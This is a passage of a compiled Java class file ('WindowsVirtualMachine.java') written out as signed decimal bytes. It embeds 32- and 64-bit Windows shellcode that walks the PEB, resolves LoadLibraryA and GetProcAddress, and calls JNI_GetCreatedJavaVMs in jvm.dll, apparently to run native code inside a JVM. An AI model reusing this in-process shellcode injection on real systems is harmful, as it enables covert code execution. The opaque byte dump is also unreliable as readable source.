106, 1, 0, 10, 83, 111, 117, 114, 99, 101, 70, 105, 108, 101, 1, 0, 26, 87, 105, 110, 100, 111, 119, 115, 86, 105, 114, 116, 117, 97, 108, 77, 97, 99, 104, 105, 110, 101, 46, 106, 97, 118, 97, 0, 33, 0, 1, 0, 3, 0, 0, 0, 3, 0, 9, 0, 5, 0, 6, 0, 0, 0, 9, 0, 7, 0, 8, 0, 0, 0, 9, 0, 9, 0, 10, 0, 0, 0, 6, 0, 8, 0, 11, 0, 12, 0, 1, 0, 13, 0, 0, 0, 42, 0, 1, 0, 0, 0, 0, 0, 6, 16, 8, -77, 0, 14, -79, 0, 0, 0, 2, 0, 16, 0, 0, 0, 10, 0, 2, 0, 0, 0, 20, 0, 5, 0, 22, 0, 17, 0, 0, 0, 2, 0, 0, 0, 1, 0, 18, 0, 12, 0, 1, 0, 13, 0, 0, 0, 47, 0, 1, 0, 1, 0, 0, 0, 5, 42, -73, 0, 19, -79, 0, 0, 0, 2, 0, 16, 0, 0, 0, 6, 0, 1, 0, 0, 0, 18, 0, 17, 0, 0, 0, 12, 0, 1, 0, 0, 0, 5, 0, 21, 0, 22, 0, 0, 1, -120, 0, 23, 0, 24, 0, 1, 0, 25, 0, 0, 0, 4, 0, 1, 0, 26, 0, 9, 0, 28, 0, 12, 0, 2, 0, 25, 0, 0, 0, 4, 0, 1, 0, 29, 0, 13, 0, 0, 18, 97, 0, 9, 0, 12, 0, 0, 16, -72, 1, 75, 18, 31, 18, 33, -74, 0, 35, 76, 43, 4, -74, 0, 41, 43, 1, -74, 0, 47, -64, 0, 31, 75, -89, 0, 13, 76, -69, 0, 51, 89, 43, -73, 0, 53, -65, 42, 20, 0, 56, -74, 0, 58, 64, 17, 1, 120, -68, 8, 89, 3, 16, 72, 84, 89, 4, 16, -125, 84, 89, 5, 16, -20, 84, 89, 6, 16, 40, 84, 89, 7, 16, 72, 84, 89, 8, 16, -125, 84, 89, 16, 6, 16, -28, 84, 89, 16, 7, 16, -16, 84, 89, 16, 8, 16, 72, 84, 89, 16, 9, 16, 49, 84, 89, 16, 10, 16, -55, 84, 89, 16, 11, 16, 101, 84, 89, 16, 12, 16, 72, 84, 89, 16, 13, 16, -117, 84, 89, 16, 14, 16, 65, 84, 89, 16, 15, 16, 96, 84, 89, 16, 16, 16, 72, 84, 89, 16, 17, 16, -117, 84, 89, 16, 18, 16, 64, 84, 89, 16, 19, 16, 24, 84, 89, 16, 20, 16, 72, 84, 89, 16, 21, 16, -117, 84, 89, 16, 22, 16, 112, 84, 89, 16, 23, 16, 32, 84, 89, 16, 24, 16, 72, 84, 89, 16, 25, 16, -83, 84, 89, 16, 26, 16, 72, 84, 89, 16, 27, 16, -106, 84, 89, 16, 28, 16, 72, 84, 89, 
        16, 29, 16, -83, 84, 89, 16, 30, 16, 72, 84, 89, 16, 31, 16, -117, 84, 89, 16, 32, 16, 88, 84, 89, 16, 33, 16, 32, 84, 89, 16, 34, 16, 77, 84, 89, 16, 35, 16, 49, 84, 89, 16, 36, 16, -64, 84, 89, 16, 37, 16, 68, 84, 89, 16, 38, 16, -117, 84, 89, 16, 39, 16, 67, 84, 89, 16, 40, 16, 60, 84, 89, 16, 41, 16, 76, 84, 89, 16, 42, 16, -119, 84, 89, 16, 43, 16, -62, 84, 89, 16, 44, 16, 72, 84, 89, 16, 45, 4, 84, 89, 16, 46, 16, -38, 84, 89, 16, 47, 16, 68, 84, 89, 16, 48, 16, -117, 84, 89, 16, 49, 16, -126, 84, 89, 16, 50, 16, -120, 84, 89, 16, 54, 16, 73, 84, 89, 16, 55, 4, 84, 89, 16, 56, 16, -40, 84, 89, 16, 57, 16, 72, 84, 89, 16, 58, 16, 49, 84, 89, 16, 59, 16, -10, 84, 89, 16, 60, 16, 65, 84, 89, 16, 61, 16, -117, 84, 89, 16, 62, 16, 112, 84, 89, 16, 63, 16, 32, 84, 89, 16, 64, 16, 72, 84, 89, 16, 65, 4, 84, 89, 16, 66, 16, -34, 84, 89, 16, 67, 16, 72, 84, 89, 16, 68, 16, 49, 84, 89, 16, 69, 16, -55, 84, 89, 16, 70, 16, 73, 84, 89, 16, 71, 16, -71, 84, 89, 16, 72, 16, 71, 84, 89, 16, 73, 16, 101, 84, 89, 16, 74, 16, 116, 84, 89, 16, 75, 16, 80, 84, 89, 16, 76, 16, 114, 84, 89, 16, 77, 16, 111, 84, 89, 16, 78, 16, 99, 84, 89, 16, 79, 16, 65, 84, 89, 16, 80, 16, 72, 84, 89, 16, 81, 2, 84, 89, 16, 82, 16, -63, 84, 89, 16, 83, 16, 72, 84, 89, 16, 84, 16, 49, 84, 89, 16, 85, 16, -64, 84, 89, 16, 86, 16, -117, 84, 89, 16, 87, 7, 84, 89, 16, 88, 16, -114, 84, 89, 16, 89, 16, 72, 84, 89, 16, 90, 4, 84, 89, 16, 91, 16, -40, 84, 89, 16, 92, 16, 76, 84, 89, 16, 93, 16, 57, 84, 89, 16, 94, 16, 8, 84, 89, 16, 95, 16, 117, 84, 89, 16, 96, 16, -17, 84, 89, 16, 97, 16, 72, 84, 89, 16, 98, 16, 49, 84, 89, 16, 99, 16, -10, 84, 89, 16, 100, 16, 65, 84, 89, 16, 101, 16, -117, 84, 89, 16, 102, 16, 112, 84, 89, 16, 103, 16, 36, 84, 89, 16, 104, 16, 72, 84, 89, 16, 105, 4, 84, 89, 16, 106, 16, -34, 84, 89, 16, 107, 16, 102, 84, 89, 16, 108, 16, -117, 84, 89, 16, 109, 16, 12, 84, 89, 16, 110, 16, 78, 84, 89, 16, 111, 16, 72, 84, 89, 16, 112, 16, 49, 84, 89, 16, 113, 16, -10, 84, 89, 16, 114, 16, 65, 84, 89, 16, 115, 16, -117, 84, 89, 16, 116, 16, 112, 84, 89, 16, 117, 16, 28, 84, 89, 16, 118, 16, 72, 84, 89, 16, 119, 4, 84, 89, 16, 120, 16, -34, 84, 89, 16, 121, 16, 72, 84, 89, 16, 122, 16, 49, 84, 89, 16, 123, 16, -46, 84, 89, 16, 124, 16, -117, 84, 89, 16, 125, 16, 20, 84, 89, 16, 126, 16, -114, 84, 89, 16, 127, 16, 72, 84, 89, 17, 0, -128, 4, 84, 89, 17, 0, -127, 16, -38, 84, 89, 17, 0, -126, 16, 72, 84, 89, 17, 0, -125, 16, -119, 84, 89, 17, 0, -124, 16, -41, 84, 89, 17, 0, -123, 16, -71, 84, 89, 17, 0, -122, 16, 97, 84, 89, 17, 0, -121, 16, 114, 84, 89, 17, 0, -120, 16, 121, 84, 89, 17, 0, -119, 16, 65, 84, 89, 17, 0, -118, 16, 81, 84, 89, 17, 0, -117, 16, 72, 84, 89, 17, 0, -116, 16, -71, 84, 89, 17, 0, -115, 16, 76, 84, 89, 17, 0, -114, 16, 111, 84, 89, 17, 0, -113, 16, 97, 84, 89, 17, 0, -112, 16, 100, 84, 89, 17, 0, -111, 16, 76, 84, 89, 17, 0, -110, 16, 105, 84, 89, 17, 0, -109, 16, 98, 84, 89, 17, 0, -108, 16, 114, 84, 89, 17, 0, -107, 16, 81, 84, 89, 17, 0, -106, 16, 72, 84, 89, 17, 0, -105, 16, -119, 84, 89, 17, 0, -104, 16, -30, 84, 89, 17, 0, -103, 16, 72, 84, 89, 17, 0, -102, 16, -119, 84, 89, 17, 0, -101, 16, -39, 84, 89, 17, 0, -100, 16, 72, 84, 89, 17, 0, -99, 16, -125, 84, 89, 17, 0, -98, 16, -20, 84, 89, 17, 0, -97, 16, 48, 84, 89, 17, 0, -96, 2, 84, 89, 17, 0, -95, 16, -41, 84, 89, 17, 0, -94, 16, 72, 84, 89, 17, 0, -93, 16, -125, 84, 89, 17, 0, -92, 16, -60, 84, 89, 17, 0, -91, 16, 48, 84, 89, 17, 0, -90, 16, 72, 84, 89, 17, 0, -89, 16, -125, 84, 89, 17, 0, -88, 16, -60, 84, 89, 17, 0, -87, 16, 16, 84, 89, 17, 0, -86, 16, 72, 84, 89, 17, 0, -85, 16, -119, 84, 89, 17, 0, -84, 16, -58, 84, 89, 17, 0, -83, 16, -71, 84, 89, 17, 0, -82, 16, 108, 84, 89, 17, 0, -81, 16, 108, 84, 89, 17, 0, -78, 16, 81, 84, 89, 17, 0, -77, 16, -71, 84, 89, 17, 0, -76, 16, 106, 84, 89, 17, 0, -75, 16, 118, 84, 89, 17, 0, -74, 16, 109, 84, 89, 17, 0, -72, 16, 81, 84, 89, 17, 0, -71, 16, 72, 84, 89, 17, 0, -70, 16, -119, 84, 89, 17, 0, -69, 16, -31, 84, 89, 17, 0, -68, 16, 72, 84, 89, 17, 0, -67, 16, -125, 84, 89, 17, 0, -66, 16, -20, 84, 89, 17, 0, -65, 16, 48, 84, 89, 17, 0, -64, 2, 84, 89, 17, 
        0, -63, 16, -42, 84, 89, 17, 0, -62, 16, 72, 84, 89, 17, 0, -61, 16, -125, 84, 89, 17, 0, -60, 16, -60, 84, 89, 17, 0, -59, 16, 48, 84, 89, 17, 0, -58, 16, 72, 84, 89, 17, 0, -57, 16, -125, 84, 89, 17, 0, -56, 16, -60, 84, 89, 17, 0, -55, 16, 16, 84, 89, 17, 0, -54, 16, 73, 84, 89, 17, 0, -53, 16, -119, 84, 89, 17, 0, -52, 16, -57, 84, 89, 17, 0, -51, 16, 72, 84, 89, 17, 0, -50, 16, 49, 84, 89, 17, 0, -49, 16, -55, 84, 89, 17, 0, -48, 16, 72, 84, 89, 17, 0, -47, 16, -71, 84, 89, 17, 0, -46, 16, 118, 84, 89, 17, 0, -45, 16, 97, 84, 89, 17, 0, -44, 16, 86, 84, 89, 17, 0, -43, 16, 77, 84, 89, 17, 0, -42, 16, 115, 84, 89, 17, 0, -38, 16, 81, 84, 89, 17, 0, -37, 16, 72, 84, 89, 17, 0, -36, 16, -71, 84, 89, 17, 0, -35, 16, 114, 84, 89, 17, 0, -34, 16, 101, 84, 89, 17, 0, -33, 16, 97, 84, 89, 17, 0, -32, 16, 116, 84, 89, 17, 0, -31, 16, 101, 84, 89, 17, 0, -30, 16, 100, 84, 89, 17, 0, -29, 16, 74, 84, 89, 17, 0, -28, 16, 97, 84, 89, 17, 0, -27, 16, 81, 84, 89, 17, 0, -26, 16, 72, 84, 89, 17, 0, -25, 16, -71, 84, 89, 17, 0, -24, 16, 74, 84, 89, 17, 0, -23, 16, 78, 84, 89, 17, 0, -22, 16, 73, 84, 89, 17, 0, -21, 16, 95, 84, 89, 17, 0, -20, 16, 71, 84, 89, 17, 0, -19, 16, 101, 84, 89, 17, 0, -18, 16, 116, 84, 89, 17, 0, -17, 16, 67, 84, 89, 17, 0, -16, 16, 81, 84, 89, 17, 0, -15, 16, 72, 84, 89, 17, 0, -14, 16, -119, 84, 89, 17, 0, -13, 16, -30, 84, 89, 17, 0, -12, 16, 76, 84, 89, 17, 0, -11, 16, -119, 84, 89, 17, 0, -10, 16, -7, 84, 89, 17, 0, -9, 16, 72, 84, 89, 17, 0, -8, 16, -125, 84, 89, 17, 0, -7, 16, -20, 84, 89, 17, 0, -6, 16, 40, 84, 89, 17, 0, -5, 2, 84, 89, 17, 0, -4, 16, -41, 84, 89, 17, 0, -3, 16, 72, 84, 89, 17, 0, -2, 16, -125, 84, 89, 17, 0, -1, 16, -60, 84, 89, 17, 1, 0, 16, 40, 84, 89, 17, 1, 1, 16, 72, 84, 89, 17, 1, 2, 16, -125, 84, 89, 17, 1, 3, 16, -60, 84, 89, 17, 1, 4, 16, 24, 84, 89, 17, 1, 5, 16, 73, 84, 89, 17, 1, 6, 16, -119, 84, 89, 17, 1, 7, 16, -57, 84, 89, 17, 1, 8, 16, 72, 84, 89, 17, 1, 9, 16, -125, 84, 89, 17, 1, 10, 16, -20, 84, 89, 17, 1, 11, 16, 40, 84, 89, 17, 1, 12, 16, 72, 84, 89, 17, 1, 13, 16, -119, 84, 89, 17, 1, 14, 16, -31, 84, 89, 17, 1, 15, 16, -70, 84, 89, 17, 1, 16, 4, 84, 89, 17, 1, 20, 16, 73, 84, 89, 17, 1, 21, 16, -119, 84, 89, 17, 1, 22, 16, -56, 84, 89, 17, 1, 23, 16, 73, 84, 89, 17, 1, 24, 16, -125, 84, 89, 17, 1, 25, 16, -64, 84, 89, 17, 1, 26, 16, 8, 84, 89, 17, 1, 27, 16, 72, 84, 89, 17, 1, 28, 16, -125, 84, 89, 17, 1, 29, 16, -20, 84, 89, 17, 1, 30, 16, 40, 84, 89, 17, 1, 31, 16, 65, 84, 89, 17, 1, 32, 2, 84, 89, 17, 1, 33, 16, -41, 84, 89, 17, 1, 34, 16, 72, 84, 89, 17, 1, 35, 16, -125, 84, 89, 17, 1, 36, 16, -60, 84, 89, 17, 1, 37, 16, 40, 84, 89, 17, 1, 38, 16, 72, 84, 89, 17, 1, 39, 16, -117, 84, 89, 17, 1, 40, 16, 9, 84, 89, 17, 1, 41, 16, 72, 84, 89, 17, 1, 42, 16, -125, 84, 89, 17, 1, 43, 16, -20, 84, 89, 17, 1, 44, 16, 32, 84, 89, 17, 1, 45, 16, 84, 84, 89, 17, 1, 46, 16, 72, 84, 89, 17, 1, 47, 16, -119, 84, 89, 17, 1, 48, 16, -30, 84, 89, 17, 1, 49, 16, 77, 84, 89, 17, 1, 50, 16, 49, 84, 89, 17, 1, 51, 16, -64, 84, 89, 17, 1, 52, 16, 76, 84, 89, 17, 1, 53, 16, -117, 84, 89, 17, 1, 54, 16, 57, 84, 89, 17, 1, 55, 16, 77, 84, 89, 17, 1, 56, 16, -117, 84, 89, 17, 1, 57, 16, 127, 84, 89, 17, 1, 58, 16, 32, 84, 89, 17, 1, 59, 16, 73, 84, 89, 17, 1, 60, 16, -119, 84, 89, 17, 1, 61, 16, -50, 84, 89, 17, 1, 62, 16, 65, 84, 89, 17, 1, 63, 2, 84, 89, 17, 1, 64, 16, -41, 84, 89, 17, 1, 65, 16, 76, 84, 89, 17, 1, 66, 16, -119, 84, 89, 17, 1, 67, 16, -15, 84, 89, 17, 1, 68, 16, 72, 84, 89, 17, 1, 69, 16, -70, 84, 89, 17, 1, 70, 16, 72, 84, 89, 17, 1, 71, 16, 71, 84, 89, 17, 1, 72, 16, 70, 84, 89, 17, 1, 73, 16, 69, 84, 89, 17, 1, 74, 16, 68, 84, 89, 17, 1, 75, 16, 67, 84, 89, 17, 1, 76, 16, 66, 84, 89, 17, 1, 77, 16, 65, 84, 89, 17, 1, 78, 16, 65, 84, 89, 17, 1, 79, 16, -72, 84, 89, 17, 1, 81, 5, 84, 89, 17, 1, 82, 4, 84, 89, 17, 1, 83, 16, 48, 84, 89, 17, 1, 84, 16, 77, 84, 89, 17, 1, 85, 16, -117, 84, 89, 17, 1, 86, 16, 62, 84, 89, 17, 1, 87, 16, 77, 84, 
        89, 17, 1, 88, 16, -117, 84, 89, 17, 1, 89, 16, 127, 84, 89, 17, 1, 90, 16, 48, 84, 89, 17, 1, 91, 16, 72, 84, 89, 17, 1, 92, 16, -125, 84, 89, 17, 1, 93, 16, -20, 84, 89, 17, 1, 94, 16, 32, 84, 89, 17, 1, 95, 16, 65, 84, 89, 17, 1, 96, 2, 84, 89, 17, 1, 97, 16, -41, 84, 89, 17, 1, 98, 16, 72, 84, 89, 17, 1, 99, 16, -125, 84, 89, 17, 1, 100, 16, -60, 84, 89, 17, 1, 101, 16, 32, 84, 89, 17, 1, 102, 16, 76, 84, 89, 17, 1, 103, 16, -119, 84, 89, 17, 1, 104, 16, -15, 84, 89, 17, 1, 105, 16, 77, 84, 89, 17, 1, 106, 16, -117, 84, 89, 17, 1, 107, 16, 62, 84, 89, 17, 1, 108, 16, 77, 84, 89, 17, 1, 109, 16, -117, 84, 89, 17, 1, 110, 16, 127, 84, 89, 17, 1, 111, 16, 40, 84, 89, 17, 1, 112, 16, 65, 84, 89, 17, 1, 113, 2, 84, 89, 17, 1, 114, 16, -41, 84, 89, 17, 1, 115, 16, 72, 84, 89, 17, 1, 116, 16, -125, 84, 89, 17, 1, 117, 16, -60, 84, 89, 17, 1, 118, 16, 120, 84, 89, 17, 1, 119, 16, -61, 84, 78, 16, 8, -68, 8, 89, 3, 16, 72, 84, 89, 4, 16, 71, 84, 89, 5, 16, 70, 84, 89, 6, 16, 69, 84, 89, 7, 16, 68, 84, 89, 8, 16, 67, 84, 89, 16, 6, 16, 66, 84, 89, 16, 7, 16, 65, 84, 58, 4, -78, 0, 14, 7, -96, 6, 0, 17, 0, -13, -68, 8, 89, 3, 16, -112, 84, 89, 4, 16, -112, 84, 89, 5, 16, -112, 84, 89, 6, 16, 51, 84, 89, 7, 16, -55, 84, 89, 8, 16, 100, 84, 89, 16, 6, 16, -95, 84, 89, 16, 7, 16, 48, 84, 89, 16, 11, 16, -117, 84, 89, 16, 12, 16, 64, 84, 89, 16, 13, 16, 12, 84, 89, 16, 14, 16, -117, 84, 89, 16, 15, 16, 112, 84, 89, 16, 16, 16, 20, 84, 89, 16, 17, 16, -83, 84, 89, 16, 18, 16, -106, 84, 89, 16, 19, 16, -83, 84, 89, 16, 20, 16, -117, 84, 89, 16, 21, 16, 88, 84, 89, 16, 22, 16, 16, 84, 89, 16, 23, 16, -117, 84, 89, 16, 24, 16, 83, 84, 89, 16, 25, 16, 60, 84, 89, 16, 26, 6, 84, 89, 16, 27, 16, -45, 84, 89, 16, 28, 16, -117, 84, 89, 16, 29, 16, 82, 84, 89, 16, 30, 16, 120, 84, 89, 16, 31, 6, 84, 89, 16, 32, 16, -45, 84, 89, 16, 33, 16, 51, 84, 89, 16, 34, 16, -55, 84, 89, 16, 35, 16, -117, 84, 89, 16, 36, 16, 114, 84, 89, 16, 37, 16, 32, 84, 89, 16, 38, 6, 84, 89, 16, 39, 16, -13, 84, 89, 16, 40, 16, 65, 84, 89, 16, 41, 16, -83, 84, 89, 16, 42, 6, 84, 89, 16, 43, 16, -61, 84, 89, 16, 44, 16, -127, 84, 89, 16, 45, 16, 56, 84, 89, 16, 46, 16, 71, 84, 89, 16, 47, 16, 101, 84, 89, 16, 48, 16, 116, 84, 89, 16, 49, 16, 80, 84, 89, 16, 50, 16, 117, 84, 89, 16, 51, 16, -12, 84, 89, 16, 52, 16, -127, 84, 89, 16, 53, 16, 120, 84, 89, 16, 54, 7, 84, 89, 16, 55, 16, 114, 84, 89, 16, 56, 16, 111, 84, 89, 16, 57, 16, 99, 84, 89, 16, 58, 16, 65, 84, 89, 16, 59, 16, 117, 84, 89, 16, 60, 16, -21, 84, 89, 16, 61, 16, -127, 84, 89, 16, 62, 16, 120, 84, 89, 16, 63, 16, 8, 84, 89, 16, 64, 16, 100, 84, 89, 16, 65, 16, 100, 84, 89, 16, 66, 16, 114, 84, 89, 16, 67, 16, 101, 84, 89, 16, 68, 16, 117, 84, 89, 16, 69, 16, -30, 84, 89, 16, 70, 16, -117, 84, 89, 16, 71, 16, 114, 84, 89, 16, 72, 16, 36, 84, 89, 16, 73, 6, 84, 89, 16, 74, 16, -13, 84, 89, 16, 75, 16, 102, 84, 89, 16, 76, 16, -117, 84, 89, 16, 77, 16, 12, 84, 89, 16, 78, 16, 78, 84, 89, 16, 79, 16, 73, 84, 89, 16, 80, 16, -117, 84, 89, 16, 81, 16, 114, 84, 89, 16, 82, 16, 28, 84, 89, 16, 83, 6, 84, 89, 16, 84, 16, -13, 84, 89, 16, 85, 16, -117, 84, 89, 16, 86, 16, 20, 84, 89, 16, 87, 16, -114, 84, 89, 16, 88, 6, 84, 89, 16, 89, 16, -45, 84, 89, 16, 90, 16, 82, 84, 89, 16, 91, 16, 51, 84, 89, 16, 92, 16, -55, 84, 89, 16, 93, 16, 81, 84, 89, 16, 94, 16, 104, 84, 89, 16, 95, 16, 97, 84, 89, 16, 96, 16, 114, 84, 89, 16, 97, 16, 121, 84, 89, 16, 98, 16, 65, 84, 89, 16, 99, 16, 104, 84, 89, 16, 100, 16, 76, 84, 89, 16, 101, 16, 105, 84, 89, 16, 102, 16, 98, 84, 89, 16, 103, 16, 114, 84, 89, 16, 104, 16, 104, 84, 89, 16, 105, 16, 76, 84, 89, 16, 106, 16, 111, 84, 89, 16, 107, 16, 97, 84, 89, 16, 108, 16, 100, 84, 89, 16, 109, 16, 84, 84, 89, 16, 110, 16, 83, 84, 89, 16, 111, 2, 84, 89, 16, 112, 16, -46, 84, 89, 16, 113, 16, -125, 84, 89, 16, 114, 16, -60, 84, 89, 16, 115, 16, 12, 84, 89, 16, 116, 16, 89, 84, 89, 16, 117, 16, 80, 84, 89, 16, 118, 16, 102, 84, 89, 16, 119, 16, -71, 84, 89, 16, 120, 16, 51, 84, 89, 16, 121, 16, 50, 84, 89, 16, 122, 16, 81, 84, 89, 16, 123, 16, 104, 84, 89, 16, 124, 16, 106, 84, 
        89, 16, 125, 16, 118, 84, 89, 16, 126, 16, 109, 84, 89, 17, 0, -128, 16, 84, 84, 89, 17, 0, -127, 2, 84, 89, 17, 0, -126, 16, -48, 84, 89, 17, 0, -125, 16, -117, 84, 89, 17, 0, -124, 16, -40, 84, 89, 17, 0, -123, 16, -125, 84, 89, 17, 0, -122, 16, -60, 84, 89, 17, 0, -121, 16, 12, 84, 89, 17, 0, -120, 16, 90, 84, 89, 17, 0, -119, 16, 51, 84, 89, 17, 0, -118, 16, -55, 84, 89, 17, 0, -117, 16, 81, 84, 89, 17, 0, -116, 16, 106, 84, 89, 17, 0, -115, 16, 115, 84, 89, 17, 0, -114, 16, 104, 84, 89, 17, 0, -113, 16, 118, 84, 89, 17, 0, -112, 16, 97, 84, 89, 17, 0, -111, 16, 86, 84, 89, 17, 0, -110, 16, 77, 84, 89, 17, 0, -109, 16, 104, 84, 89, 17, 0, -108, 16, 101, 84, 89, 17, 0, -107, 16, 100, 84, 89, 17, 0, -106, 16, 74, 84, 89, 17, 0, -105, 16, 97, 84, 89, 17, 0, -104, 16, 104, 84, 89, 17, 0, -103, 16, 114, 84, 89, 17, 0, -102, 16, 101, 84, 89, 17, 0, -101, 16, 97, 84, 89, 17, 0, -100, 16, 116, 84, 89, 17, 0, -99, 16, 104, 84, 89, 17, 0, -98, 16, 71, 84, 89, 17, 0, -97, 16, 101, 84, 89, 17, 0, -96, 16, 116, 84, 89, 17, 0, -95, 16, 67, 84, 89, 17, 0, -94, 16, 104, 84, 89, 17, 0, -93, 16, 74, 84, 89, 17, 0, -92, 16, 78, 84, 89, 17, 0, -91, 16, 73, 84, 89, 17, 0, -90, 16, 95, 84, 89, 17, 0, -89, 16, 84, 84, 89, 17, 0, -88, 16, 83, 84, 89, 17, 0, -87, 2, 84, 89, 17, 0, -86, 16, -46, 84, 89, 17, 0, -85, 16, -119, 84, 89, 17, 0, -84, 16, 69, 84, 89, 17, 0, -83, 16, -16, 84, 89, 17, 0, -82, 16, 84, 84, 89, 17, 0, -81, 16, 106, 84, 89, 17, 0, -80, 4, 84, 89, 17, 0, -79, 16, 84, 84, 89, 17, 0, -78, 16, 89, 84, 89, 17, 0, -77, 16, -125, 84, 89, 17, 0, -76, 16, -63, 84, 89, 17, 0, -75, 16, 16, 84, 89, 17, 0, -74, 16, 81, 84, 89, 17, 0, -73, 16, 84, 84, 89, 17, 0, -72, 16, 89, 84, 89, 17, 0, -71, 16, 106, 84, 89, 17, 0, -70, 4, 84, 89, 17, 0, -69, 16, 81, 84, 89, 17, 0, -68, 2, 84, 89, 17, 0, -67, 16, -48, 84, 89, 17, 0, -66, 16, -117, 84, 89, 17, 0, -65, 16, -63, 84, 89, 17, 0, -64, 16, -125, 84, 89, 17, 0, -63, 16, -20, 84, 89, 17, 0, -62, 16, 48, 84, 89, 17, 0, -61, 16, 106, 84, 89, 17, 0, -59, 16, 84, 84, 89, 17, 0, -58, 16, 89, 84, 89, 17, 0, -57, 16, -125, 84, 89, 17, 0, -56, 16, -63, 84, 89, 17, 0, -55, 16, 16, 84, 89, 17, 0, -54, 16, 81, 84, 89, 17, 0, -53, 16, -117, 84, 89, 17, 0, -51, 16, 80, 84, 89, 17, 0, -50, 16, -117, 84, 89, 17, 0, -49, 16, 24, 84, 89, 17, 0, -48, 16, -117, 84, 89, 17, 0, -47, 16, 67, 84, 89, 17, 0, -46, 16, 16, 84, 89, 17, 0, -45, 2, 84, 89, 17, 0, -44, 16, -48, 84, 89, 17, 0, -43, 16, -117, 84, 89, 17, 0, -42, 16, 67, 84, 89, 17, 0, -41, 16, 24, 84, 89, 17, 0, -40, 16, 104, 84, 89, 17, 0, -38, 5, 84, 89, 17, 0, -37, 4, 84, 89, 17, 0, -36, 16, 48, 84, 89, 17, 0, -35, 16, 104, 84, 89, 17, 0, -34, 16, 68, 84, 89, 17, 0, -33, 16, 67, 84, 89, 17, 0, -32, 16, 66, 84, 89, 17, 0, -31, 16, 65, 84, 89, 17, 0, -30, 16, -125, 84, 89, 17, 0, -29, 16, -20, 84, 89, 17, 0, -28, 7, 84, 89, 17, 0, -27, 2, 84, 89, 17, 0, -26, 16, -48, 84, 89, 17, 0, -25, 16, -125, 84, 89, 17, 0, -24, 16, -20, 84, 89, 17, 0, -23, 16, 12, 84, 89, 17, 0, -22, 16, -117, 84, 89, 17, 0, -21, 16, 67, 84, 89, 17, 0, -20, 16, 20, 84, 89, 17, 0, -19, 2, 84, 89, 17, 0, -18, 16, -48, 84, 89, 17, 0, -17, 16, -125, 84, 89, 17, 0, -16, 16, -60, 84, 89, 17, 0, -15, 16, 92, 84, 89, 17, 0, -14, 16, -61, 84, 78, 7, -68, 8, 89, 3, 16, 68, 84, 89, 4, 16, 67, 84, 89, 5, 16, 66, 84, 89, 6, 16, 65, 84, 58, 4, 45, 25, 4, 31, -78, 0, 14, -123, 97, -78, 0, 14, -72, 0, 62, -72, 0, 66, 78, -78, 0, 70, 16, 7, 16, 50, 84, 18, 72, -72, 0, 74, 20, 0, 80, 45, 18, 82, 18, 82, 3, -67, 0, 3, -72, 0, 83, -89, 0, 11, 58, 5, 25, 5, -74, 0, 85, -79, 42, 31, -78, 0, 14, -123, 97, -74, 0, 88, 55, 5, -78, 0, 14, 7, -96, 0, 17, 42, 22, 5, 20, 0, 91, 97, 5, -74, 0, 93, -89, 0, 14, 42, 22, 5, 20, 0, 97, 97, 5, -74, 0, 93, 18, 99, -72, 0, 101, 58, 7, 25, 7, 6, -67, 0, 36, 89, 3, -78, 0, 105, 83, 89, 4, -78, 0, 111, 83, 89, 5, -78, 0, 111, 83, -74, 0, 114, 58, 8, 25, 8, 4, -74, 0, 118, 25, 8, 6, -67, 0, 3, 89, 3, 31, -72, 0, 121, 83, 89, 4, 4, -72, 0, 125, 83, 89, 5, 3, -72, 0, 125, 83, -74, 0, -128, 58, 9, -69, 0, -124, 89, -78, 0, -122, -72, 0, 101, -78, 0, 70, 
        -73, 0, -120, 58, 10, 25, 7, 18, -117, 4, -67, 0, 36, 89, 3, 18, -115, 83, -74, 0, -113, 58, 11, 25, 11, 25, 9, 4, -67, 0, 3, 89, 3, 4, -67, 0, -124, 89, 3, 25, 10, 83, 83, -74, 0, -109, 87, -89, 0, 13, 58, 7, 25, 7, -74, 0, -103, 25, 7, -65, -79, 0, 3, 0, 2, 0, 24, 0, 27, 0, 29, 15, -39, 15, -19, 15, -16, 0, 29, 16, 36, 16, -86, 16, -83, 0, -102, 0, 4, 0, 16, 0, 0, 0, -98, 0, 39, 0, 0, 0, 29, 0, 2, 0, 31, 0, 10, 0, 32, 0, 15, 0, 33, 0, 24, 0, 34, 0, 28, 0, 35, 0, 37, 0, 38, 0, 45, 0, 41, 9, -118, 0, 42, 9, -70, 0, 43, 9, -63, 0, 44, 15, -91, 0, 45, 15, -66, 0, 47, 15, -47, 0, 48, 15, -39, 0, 50, 15, -34, 0, 51, 15, -19, 0, 52, 15, -14, 0, 53, 15, -9, 0, 54, 15, -8, 0, 56, 16, 4, 0, 57, 16, 11, 0, 59, 16, 22, 0, 60, 16, 25, 0, 63, 16, 36, 0, 66, 16, 43, 0, 67, 16, 72, 0, 68, 16, 78, 0, 69, 16, 110, 0, 71, 16, -128, 0, 72, 16, -110, 0, 73, 16, -100, 0, 74, 16, -94, 0, 75, 16, -90, 0, 73, 16, -86, 0, 78, 16, -83, 0, 79, 16, -81, 0, 81, 16, -76, 0, 82, 16, -73, 0, 85, 0, 17, 0, 0, 0, -114, 0, 14, 0, 2, 16, -74, 0, -100, 0, -99, 0, 0, 0, 10, 0, 14, 0, -98, 0, -97, 0, 1, 0, 28, 0, 9, 0, -96, 0, -95, 0, 1, 0, 45, 16, -117, 0, -94, 0, -93, 0, 1, 9, -118, 7, 46, 0, -92, 0, 10, 0, 3, 9, -70, 6, -2, 0, -91, 0, 10, 0, 4, 15, -14, 0, 6, 0, -96, 0, -95, 0, 5, 16, 4, 0, -76, 0, -90, 0, -93, 0, 5, 16, 43, 0, 127, 0, -89, 0, 110, 0, 7, 16, 72, 0, 98, 0, -88, 0, -87, 0, 8, 16, 110, 0, 60, 0, -86, 0, -85, 0, 9, 16, -128, 0, 42, 0, -84, 0, -83, 0, 10, 16, -110, 0, 24, 0, -82, 0, -81, 0, 11, 16, -81, 0, 8, 0, -80, 0, -79, 0, 7, 0, -78, 0, 0, 0, 22, 0, 2, 16, 43, 0, 127, 0, -89, 0, -77, 0, 7, 16, 72, 0, 98, 0, -88, 0, -76, 0, 8, 0, -75, 0, 0, 0, 43, 0, 9, -1, 0, 27, 0, 1, 7, 0, 31, 0, 1, 7, 0, 29, 9, -2, 15, -104, 4, 7, 0, -74, 7, 0, -74, 113, 7, 0, 29, 7, -4, 0, 32, 4, 10, -9, 0, -120, 7, 0, -102, 9, 0, 9, 0, 64, 0, 65, 0, 1, 0, 13, 0, 0, 0, -117, 0, 6, 0, 5, 0, 0, 0, 35, 28, -68, 8, 78, 3, 54, 4, -89, 0, 19, 45, 21, 4, 30, 21, 4, 16, 8, 104, 123, -120, -111, 84, -124, 4, 1, 21, 4, 45, -66, -95, 